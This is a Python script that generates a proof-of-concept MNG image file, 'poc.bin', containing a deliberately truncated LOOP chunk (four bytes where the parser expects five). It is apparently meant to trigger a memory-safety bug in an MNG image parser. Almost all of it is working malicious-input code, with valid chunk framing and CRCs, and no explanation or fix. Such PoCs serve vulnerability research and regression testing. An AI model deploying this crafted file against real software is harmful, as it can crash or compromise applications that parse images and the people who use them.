#!/usr/bin/env python3
import struct
import zlib


def mng_chunk(chunk_type: bytes, data: bytes) -> bytes:
    if len(chunk_type) != 4:
        raise ValueError("chunk type must be exactly 4 bytes")
    crc = zlib.crc32(chunk_type + data) & 0xFFFFFFFF
    return struct.pack(">I", len(data)) + chunk_type + data + struct.pack(">I", crc)


def build_poc() -> bytes:
    signature = bytes((0x8A, 0x4D, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A))

    # MHDR: frame width, height, ticks/second, layer count,
    # frame count, play time, and simplicity profile.
    mhdr_data = struct.pack(
        ">7I",
        1,  # frame width
        1,  # frame height
        1,  # ticks per second
        1,  # nominal layer count
        1,  # nominal frame count
        0,  # nominal play time
        1,  # simplicity profile
    )

    # Malicious LOOP chunk: the parser expects at least five bytes,
    # but the chunk contains only four.
    loop_data = bytes((0x01, 0x00, 0x00, 0x00))

    mend_data = b""

    return (
        signature
        + mng_chunk(b"MHDR", mhdr_data)
        + mng_chunk(b"LOOP", loop_data)
        + mng_chunk(b"MEND", mend_data)
    )


def main() -> None:
    poc = build_poc()
    with open("poc.bin", "wb") as output:
        output.write(poc)


if __name__ == "__main__":
    main()